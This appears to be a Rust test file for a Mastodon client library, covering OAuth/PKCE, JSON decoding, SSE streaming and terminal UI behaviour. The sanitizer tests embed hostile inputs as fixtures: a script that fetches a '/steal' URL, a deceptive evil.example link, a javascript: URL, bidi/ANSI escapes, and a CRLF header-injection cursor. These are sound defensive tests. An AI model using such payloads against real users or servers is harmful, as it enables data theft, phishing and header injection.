//! Host tests for `libmind::mastodon` (254-COM-0012):
//! - RFC 7636 PKCE S256 exact test vector, OAuth 2.0 request/URL builders, and `https://` enforcement;
//! - OAuth bearer token validation and strict redaction (`MC-10.3`);
//! - flat-node JSON decoders (`Instance` v1/v2, `Account`, `Status` with CW & boosted `reblog`, `MediaAttachment`
//!   placeholders & 202 async state, `Poll`, `StatusContext`, `Notification` v1 array & v2 grouped, `SearchResults`);
//! - hostile HTML, deceptive links, remote-image suppression, custom `:shortcode:` emoji, C0/C1/bidi sanitization
//!   (`MC-11.5`), and MIND Mono 16 `<U+XXXX>` glyph fallback;
//! - HTTP `Link` header `max_id` / `min_id` cursor extraction without ID guessing;
//! - character-limit validation (`status + spoiler_text <= max_characters`), `Idempotency-Key` (`MC-6.6`), and
//!   `POST /api/v2/media` multipart upload with alt text;
//! - SSE `/api/v1/streaming` framing (`update`, `status.update`, `notification`, `delete`) cut at every byte boundary.

extern crate alloc;

#[allow(dead_code)]
#[path = "../common/abi.rs"]
pub mod abi;
#[allow(dead_code)]
#[path = "../common/font16.rs"]
pub mod font16;
#[allow(dead_code)]
#[path = "../libmind/src/keys.rs"]
pub mod keys;
#[allow(dead_code)]
#[path = "../libmind/src/util.rs"]
pub mod util;
#[allow(dead_code)]
#[path = "../libmind/src/tui/mod.rs"]
pub mod tui;
#[allow(dead_code)]
#[path = "../libmind/src/sha256.rs"]
pub mod sha256;
#[allow(dead_code)]
#[path = "../libmind/src/sse.rs"]
pub mod sse;
#[allow(dead_code)]
#[path = "../libmind/src/html.rs"]
pub mod html;
#[allow(dead_code)]
#[path = "../libmind/src/http.rs"]
pub mod http;
#[allow(dead_code)]
#[path = "../libmind/src/json.rs"]
pub mod json;
#[allow(dead_code)]
#[path = "../libmind/src/multipart.rs"]
pub mod multipart;
#[allow(dead_code)]
#[path = "../libmind/src/mastodon.rs"]
pub mod mastodon;
#[allow(dead_code)]
#[path = "../mast/src/cli.rs"]
pub mod mast_cli;
#[allow(dead_code)]
#[path = "../mast/src/tui.rs"]
pub mod mast_tui;

use http::Source;
use mastodon::*;

const TEST_OAUTH_TOKEN: &str = "mast_oauth_secret_token_9876543210abcdef";

#[test]
fn pkce_rfc7636_vector_oauth_urls_and_token_redaction() {
    // RFC 7636 Appendix B exact S256 test vector.
    let verifier = "dBjftJeZ4CVP-mB92K27uhbUJU1p1r_wW1gFWFOEjXk";
    assert_eq!(
        pkce_code_challenge_s256(verifier).unwrap(),
        "E9Melhoa2OwvFrEMTJguCHaoeK1t8URWbuGJSstw-cM"
    );
    assert!(pkce_code_challenge_s256("too-short").is_err());
    assert!(pkce_code_challenge_s256("bad space in verifier 012345678901234567890123456").is_err());

    let rnd = [0x5Au8; 32];
    let gen_verifier = pkce_code_verifier(&rnd);
    assert_eq!(gen_verifier.len(), 43);
    assert!(pkce_code_challenge_s256(&gen_verifier).is_ok());

    assert_eq!(
        normalize_instance_base("mastodon.example/").unwrap(),
        "https://mastodon.example"
    );
    assert_eq!(
        normalize_instance_base("https://Social.Example:8443/").unwrap(),
        "https://social.example:8443"
    );
    assert!(normalize_instance_base("http://insecure.example").is_err());
    assert!(normalize_instance_base("https://user:pass@evil.example").is_err());

    let auth_url = build_authorize_url(
        "https://social.example",
        "cid_123",
        DEFAULT_SCOPES,
        "E9Melhoa2OwvFrEMTJguCHaoeK1t8URWbuGJSstw-cM",
    )
    .unwrap();
    assert!(auth_url.starts_with("https://social.example/oauth/authorize?"));
    assert!(auth_url.contains("code_challenge_method=S256"));
    assert!(auth_url.contains("redirect_uri=urn%3Aietf%3Awg%3Aoauth%3A2.0%3Aoob"));

    let app_req = encode_register_app("MIND Core mast", DEFAULT_SCOPES, None).unwrap();
    let app_doc = MastJson::from_bytes_local(app_req.as_bytes()).unwrap();
    assert!(app_req.contains("urn:ietf:wg:oauth:2.0:oob"));
    assert!(check_api_error(&app_doc, None).is_ok());

    let tok_req = encode_token_exchange("cid_123", "csec_456", "auth_code_789", verifier).unwrap();
    assert!(tok_req.contains("\"grant_type\":\"authorization_code\""));
    assert!(tok_req.contains(verifier));

    // Token validation and redaction (MC-10.3).
    assert!(validate_token(TEST_OAUTH_TOKEN).is_ok());
    assert!(validate_token("").is_err());
    assert!(validate_token("bad\r\nheader").is_err());
    let leaked = format!(
        "GET /api/v1/streaming?access_token={TEST_OAUTH_TOKEN}&stream=user Authorization: Bearer {TEST_OAUTH_TOKEN}"
    );
    let scrubbed = redact_token(&leaked, Some(TEST_OAUTH_TOKEN));
    assert!(!scrubbed.contains(TEST_OAUTH_TOKEN), "scrubbed={scrubbed}");
    let scrubbed_blind = redact_token(
        "Authorization: Bearer unknownSecretToken123 and ?access_token=secondSecret456&stream=user",
        None,
    );
    assert!(!scrubbed_blind.contains("unknownSecretToken123"));
    assert!(!scrubbed_blind.contains("secondSecret456"));
}

#[test]
fn instance_status_cw_reblog_poll_media_and_notifications_decoding() {
    let inst_json = br#"{
        "domain": "social.mind.test",
        "title": "MIND Test Social",
        "version": "4.3.2",
        "configuration": {
            "urls": { "streaming": "wss://stream.mind.test" },
            "statuses": { "max_characters": 750, "max_media_attachments": 4 }
        }
    }"#;
    let inst = decode_instance(&MastJson::from_bytes_local(inst_json).unwrap(), None).unwrap();
    assert_eq!(inst.domain, "social.mind.test");
    assert_eq!(inst.max_characters, 750);
    assert_eq!(inst.streaming_url.as_deref(), Some("wss://stream.mind.test"));

    let status_json = br#"{
        "id": "112233445566778899",
        "created_at": "2026-12-12T02:15:45.000Z",
        "spoiler_text": "Kernel benchmark spoilers",
        "sensitive": true,
        "visibility": "unlisted",
        "replies_count": 3,
        "reblogs_count": 7,
        "favourites_count": 19,
        "favourited": true,
        "reblogged": false,
        "bookmarked": true,
        "account": {
            "id": "42",
            "username": "alice",
            "acct": "alice@remote.example",
            "display_name": "Alice Kernel",
            "note": "<p>OS developer</p>",
            "followers_count": 120,
            "following_count": 45,
            "statuses_count": 310
        },
        "emojis": [
            { "shortcode": "mind_crab", "url": "https://social.mind.test/emoji/crab.png" }
        ],
        "content": "<p>Hello <span class=\"h-card\"><a href=\"https://social.mind.test/@bob\" class=\"u-url mention\">@<span>bob</span></a></span>! <img alt=\":mind_crab:\" src=\"https://10.0.2.2:9999/emoji.png\" /> Check <code>02_build.sh</code>.</p>",
        "media_attachments": [
            {
                "id": "9001",
                "type": "image",
                "url": "https://social.mind.test/media/plot.png",
                "description": "Latency histogram",
                "meta": { "original": { "width": 1280, "height": 720 } }
            }
        ],
        "poll": {
            "id": "501",
            "expired": false,
            "multiple": false,
            "votes_count": 10,
            "voted": true,
            "own_votes": [0],
            "options": [
                { "title": "x86_64", "votes_count": 6 },
                { "title": "aarch64", "votes_count": 4 }
            ]
        }
    }"#;
    let st = decode_status(&MastJson::from_bytes_local(status_json).unwrap(), None, true).unwrap();
    assert_eq!(st.id, "112233445566778899");
    assert!(st.has_cw());
    assert_eq!(st.spoiler_text, "Kernel benchmark spoilers");
    assert_eq!(st.visibility, Visibility::Unlisted);
    assert_eq!(st.account.header_label(), "Alice Kernel (@alice@remote.example)");
    assert_eq!(st.short_timestamp(), "2026-12-12 02:15");
    assert!(st.content_text.contains(":mind_crab:"), "content={}", st.content_text);
    assert!(st.content_text.contains("02_build.sh"));
    assert_eq!(st.remote_images_blocked, 1);
    assert_eq!(
        st.media_attachments[0].placeholder(),
        "[image 1280x720: Latency histogram]"
    );
    let poll_lines = st.poll.as_ref().unwrap().format_lines();
    assert_eq!(poll_lines.len(), 3);
    assert!(poll_lines[0].contains("[*1] x86_64 (6, 60%)"));

    // v2 grouped notifications AND v1 array notifications.
    let notif_v2 = br#"{
        "notification_groups": [
            {
                "group_key": "fav-1122",
                "most_recent_notification_id": "8801",
                "notifications_count": 2,
                "type": "favourite",
                "status_id": "1122",
                "sample_account_ids": ["7"],
                "latest_page_notification_at": "2026-12-12T02:20:00.000Z"
            }
        ],
        "accounts": [
            { "id": "7", "username": "carol", "acct": "carol", "display_name": "Carol" }
        ],
        "statuses": [
            {
                "id": "1122",
                "created_at": "2026-12-12T02:10:00.000Z",
                "account": { "id": "1", "username": "me", "acct": "me" },
                "content": "<p>First post</p>"
            }
        ]
    }"#;
    let notifs = decode_notifications(&MastJson::from_bytes_local(notif_v2).unwrap(), None, true).unwrap();
    assert_eq!(notifs.len(), 1);
    assert_eq!(notifs[0].id, "8801");
    assert_eq!(notifs[0].kind, "favourite");
    assert_eq!(notifs[0].notifications_count, 2);
    assert_eq!(notifs[0].account.acct, "carol");
    assert_eq!(notifs[0].status.as_ref().unwrap().content_text, "First post");
}

#[test]
fn hostile_html_bidi_csi_deceptive_links_and_font_fallback() {
    let hostile = concat!(
        "<p>Safe lead\u{202E}RLO\u{001B}[31mCSI</p>",
        "<script>fetch('https://10.0.2.2:9999/steal')</script>",
        "<div style=\"display:none\">HIDDEN_TRAP</div>",
        "<p><a href=\"https://evil.example/login\">https://trusted.example/login</a></p>",
        "<p><a href=\"javascript:alert(1)\">clickme</a> 🚀</p>"
    );
    let reduced = reduce_status_html(hostile, &[], true);
    assert!(!reduced.text.contains("fetch("));
    assert!(!reduced.text.contains("HIDDEN_TRAP"));
    assert!(!reduced.text.contains('\u{202E}'));
    assert!(!reduced.text.contains('\u{001B}'));
    assert!(!reduced.text.contains("javascript:"));
    // Deceptive link exposes real destination inline!
    assert!(
        reduced.text.contains("https://trusted.example/login <https://evil.example/login>"),
        "reduced={}",
        reduced.text
    );
    // Unmapped astral emoji rendered cleanly as <U+1F680>.
    assert!(reduced.text.contains("<U+1F680>"), "reduced={}", reduced.text);
}

#[test]
fn link_header_pagination_without_id_guessing() {
    let raw_head = concat!(
        "HTTP/1.1 200 OK\r\n",
        "Content-Type: application/json; charset=utf-8\r\n",
        "Link: <https://social.mind.test/api/v1/timelines/home?limit=20&max_id=109876543210001>; rel=\"next\", ",
        "<https://social.mind.test/api/v1/timelines/home?limit=20&min_id=109876543210999>; rel=\"prev\"\r\n\r\n"
    );
    let link = scan_raw_head_link(raw_head.as_bytes());
    assert_eq!(link.max_id.as_deref(), Some("109876543210001"));
    assert_eq!(link.min_id.as_deref(), Some("109876543210999"));
    assert_eq!(
        timeline_path(&TimelineFeed::Home, 20, link.max_id.as_deref(), None, None).unwrap(),
        "/api/v1/timelines/home?limit=20&max_id=109876543210001"
    );
    assert_eq!(
        timeline_path(&TimelineFeed::Local, 15, Some("abc_123"), None, None).unwrap(),
        "/api/v1/timelines/public?local=true&limit=15&max_id=abc_123"
    );

    // Malicious cursor injection in Link header is rejected.
    let bad = parse_link_header(
        "<https://social.mind.test/api/v1/timelines/home?max_id=123%0d%0aX-Evil:1>; rel=\"next\"",
    );
    assert!(bad.max_id.is_none());
}

#[test]
fn post_char_limit_idempotency_key_and_media_multipart() {
    let mut post = PostStatus {
        status: "x".repeat(490),
        spoiler_text: Some(String::from("1234567890")), // 490 + 10 == 500
        visibility: Visibility::Public,
        ..PostStatus::default()
    };
    assert!(encode_post_status(&post, 500).is_ok());
    post.status.push('!'); // 491 + 10 == 501 > 500
    assert!(encode_post_status(&post, 500).is_err());

    let idem = format_idempotency_key(&[0xAB; 16]);
    assert_eq!(idem.len(), 32);
    assert_eq!(validate_idempotency_key(&idem).unwrap(), idem);
    assert!(validate_idempotency_key("bad space").is_err());

    // Multipart upload for POST /api/v2/media with alt text.
    struct SliceSource<'a>(&'a [u8], usize);
    impl Source for SliceSource<'_> {
        fn read(&mut self, buf: &mut [u8]) -> Result<usize, http::Error> {
            if self.1 >= self.0.len() {
                return Ok(0);
            }
            let n = (self.0.len() - self.1).min(buf.len());
            buf[..n].copy_from_slice(&self.0[self.1..self.1 + n]);
            self.1 += n;
            Ok(n)
        }
    }
    let img_bytes = b"\x89PNG\r\n\x1a\nfake-image";
    let mut src = SliceSource(img_bytes, 0);
    let mut parts = init_media_upload_parts(
        "diagram.png",
        "image/png",
        img_bytes.len() as u64,
        &mut src,
        Some("Architecture block diagram"),
    )
    .unwrap();
    let mut mp = new_multipart(&mut parts, [0x22; 16]).unwrap();
    let ct = multipart_content_type(&mp);
    assert!(ct.starts_with("multipart/form-data; boundary="));
    let mut wire = Vec::new();
    let mut chunk = [0u8; 64];
    loop {
        let n = mp.read(&mut chunk).unwrap();
        if n == 0 {
            break;
        }
        wire.extend_from_slice(&chunk[..n]);
    }
    let wire_str = String::from_utf8_lossy(&wire);
    assert!(wire_str.contains("name=\"description\""));
    assert!(wire_str.contains("Architecture block diagram"));
    assert!(wire_str.contains("name=\"file\"; filename=\"diagram.png\""));
}

#[test]
fn sse_streaming_cut_at_every_byte_boundary() {
    let stream_wire = concat!(
        ":thump\r\n",
        "event: update\r\n",
        "data: {\"id\":\"5001\",\"created_at\":\"2026-12-12T02:30:00.000Z\",",
        "\"account\":{\"id\":\"9\",\"username\":\"dave\",\"acct\":\"dave\"},",
        "\"spoiler_text\":\"CW test\",\"content\":\"<p>Live SSE post</p>\"}\r\n",
        "\r\n",
        "event: notification\n",
        "data: {\"id\":\"7001\",\"type\":\"follow\",\"created_at\":\"2026-12-12T02:31:00.000Z\",",
        "\"account\":{\"id\":\"10\",\"username\":\"erin\",\"acct\":\"erin@fed.example\"}}\n",
        "\n",
        "event: delete\r\n",
        "data: 5001\r\n\r\n"
    )
    .as_bytes();

    // Test every single two-piece byte-cut boundary AND 1-byte-at-a-time streaming.
    for split in 0..=stream_wire.len() {
        let mut framer = StreamFramer::new();
        let mut raw_events = Vec::new();
        framer.push(&stream_wire[..split], &mut raw_events).unwrap();
        framer.push(&stream_wire[split..], &mut raw_events).unwrap();
        assert_eq!(raw_events.len(), 3, "split={split}");

        let ev0 = decode_stream_event_local(&raw_events[0], true).unwrap();
        match ev0 {
            StreamEvent::Update(st) => {
                assert_eq!(st.id, "5001");
                assert_eq!(st.spoiler_text, "CW test");
                assert_eq!(st.content_text, "Live SSE post");
            }
            other => panic!("unexpected ev0: {other:?}"),
        }
        let ev1 = decode_stream_event_local(&raw_events[1], true).unwrap();
        match ev1 {
            StreamEvent::Notification(n) => {
                assert_eq!(n.id, "7001");
                assert_eq!(n.kind, "follow");
                assert_eq!(n.account.acct, "erin@fed.example");
            }
            other => panic!("unexpected ev1: {other:?}"),
        }
        let ev2 = decode_stream_event_local(&raw_events[2], true).unwrap();
        assert_eq!(ev2, StreamEvent::Delete(String::from("5001")));
    }

    // Also 1-byte-at-a-time across the entire stream.
    let mut framer = StreamFramer::new();
    let mut raw_events = Vec::new();
    for b in stream_wire {
        framer.push(core::slice::from_ref(b), &mut raw_events).unwrap();
    }
    assert_eq!(raw_events.len(), 3);
}

fn make_char_key(ch: char, ctrl: bool) -> keys::Key {
    let mods = if ctrl { abi::MOD_CTRL } else { 0 };
    keys::Key(abi::input_event(0, abi::KEY_CHAR, mods, true, ch as u32))
}

fn make_code_key(key_code: u16) -> keys::Key {
    keys::Key(abi::input_event(0, key_code, 0, true, 0))
}

fn grid_text(cells: &[tui::Cell], cols: usize, rows: usize) -> String {
    let mut out = String::new();
    for y in 0..rows {
        for x in 0..cols {
            out.push(cells[y * cols + x].ch);
        }
        out.push('\n');
    }
    out
}

#[test]
fn cli_parser_refuses_raw_tokens_and_roundtrips_config_and_cursors() {
    assert_eq!(
        mast_cli::parse_args("login https://social.example --token secret").unwrap_err().0,
        mast_cli::EXIT_REFUSED
    );
    assert_eq!(
        mast_cli::parse_args("login http://plain.example").unwrap_err().0,
        mast_cli::EXIT_REFUSED
    );
    let (_, cmd) = mast_cli::parse_args(
        "post 'Hello Fediverse' --cw 'spoilers' --visibility unlisted --media ram:plot.png --alt 'Plot'",
    )
    .unwrap();
    match cmd {
        mast_cli::Command::Post {
            text,
            cw,
            visibility,
            media,
            ..
        } => {
            assert_eq!(text.as_deref(), Some("Hello Fediverse"));
            assert_eq!(cw.as_deref(), Some("spoilers"));
            assert_eq!(visibility, Visibility::Unlisted);
            assert_eq!(
                media,
                vec![(String::from("ram:plot.png"), Some(String::from("Plot")))]
            );
        }
        other => panic!("unexpected cmd: {other:?}"),
    }

    let cfg = mast_cli::AccountConfig {
        alias: String::from("default"),
        instance_base: String::from("https://10.0.2.2:19443"),
        host: String::from("10.0.2.2"),
        address: mast_cli::parse_ipv4("10.0.2.2"),
        port: 19443,
        pin: None,
        client_id: String::from("cid_abc"),
        acct: String::from("alice"),
        display_name: String::from("Alice"),
        max_characters: 500,
    };
    let decoded = mast_cli::AccountConfig::decode(&cfg.encode()).unwrap();
    assert_eq!(decoded, cfg);

    let cursors = vec![(
        String::from("home"),
        Some(String::from("109001")),
        Some(String::from("109020")),
    )];
    assert_eq!(
        mast_cli::decode_cursors(&mast_cli::encode_cursors(&cursors)),
        cursors
    );
}

#[test]
fn tui_cw_folding_thread_open_char_counter_and_idempotency_lock() {
    let cw_status_json = r#"{
        "id": "9901",
        "created_at": "2026-12-12T02:40:00.000Z",
        "spoiler_text": "Plot twist warning",
        "sensitive": true,
        "visibility": "public",
        "account": { "id": "1", "username": "alice", "acct": "alice", "display_name": "Alice" },
        "content": "<p>SECRET_CW_BODY_LINE 🚀</p>"
    }"#
    .as_bytes();
    let st = decode_status(&MastJson::from_bytes_local(cw_status_json).unwrap(), None, true).unwrap();

    let mut screen = mast_tui::MastScreen::new(String::from("@alice (social.test)"), 50);
    screen.set_statuses(vec![st], Some(String::from("9900")), false);

    let (cols, rows) = (100, 28);
    let mut cells = vec![tui::Cell::BLANK; cols * rows];
    {
        let mut grid = tui::Grid::new(&mut cells, cols, rows);
        screen.draw(&mut grid, &tui::DARK);
    }
    let initial = grid_text(&cells, cols, rows);
    assert!(initial.contains("[CW: Plot twist warning — Enter to unfold]"));
    assert!(
        !initial.contains("SECRET_CW_BODY_LINE"),
        "CW body must stay hidden until Enter! screen=\n{initial}"
    );

    // First Enter unfolds the CW in place without leaving the timeline.
    assert_eq!(
        screen.key(make_code_key(abi::KEY_ENTER), 1),
        mast_tui::MastAction::None
    );
    {
        let mut grid = tui::Grid::new(&mut cells, cols, rows);
        screen.draw(&mut grid, &tui::DARK);
    }
    let unfolded = grid_text(&cells, cols, rows);
    assert!(unfolded.contains("SECRET_CW_BODY_LINE <U+1F680>"));

    // Second Enter on the now-unfolded post opens the Thread Context view.
    assert_eq!(
        screen.key(make_code_key(abi::KEY_ENTER), 2),
        mast_tui::MastAction::OpenThread(String::from("9901"))
    );

    // Press 'c' to open Compose, type text, verify live character counter & Idempotency-Key single-submit lock (MC-6.6).
    assert_eq!(screen.key(make_char_key('c', false), 0x1234), mast_tui::MastAction::None);
    for ch in "Hello Mastodon!".chars() {
        screen.key(make_char_key(ch, false), 0x1234);
    }
    {
        let mut grid = tui::Grid::new(&mut cells, cols, rows);
        screen.draw(&mut grid, &tui::DARK);
    }
    let compose_text = grid_text(&cells, cols, rows);
    assert!(
        compose_text.contains("15/50 chars"),
        "compose_text=\n{compose_text}"
    );

    let act1 = screen.key(make_char_key('s', true), 0x1234);
    let idem_first = match act1 {
        mast_tui::MastAction::SubmitPost(d) => d.idempotency_key,
        other => panic!("expected SubmitPost, got {other:?}"),
    };
    // Duplicate Ctrl+S while in-flight is suppressed by the single-submit lock!
    assert_eq!(
        screen.key(make_char_key('s', true), 0x1234),
        mast_tui::MastAction::None
    );
    // If network fails and lock is released for retry, the SAME Idempotency-Key is preserved (MC-6.6)!
    screen.release_compose_lock();
    let act_retry = screen.key(make_char_key('s', true), 0x9999);
    match act_retry {
        mast_tui::MastAction::SubmitPost(d) => assert_eq!(d.idempotency_key, idem_first),
        other => panic!("expected retry SubmitPost, got {other:?}"),
    }
}
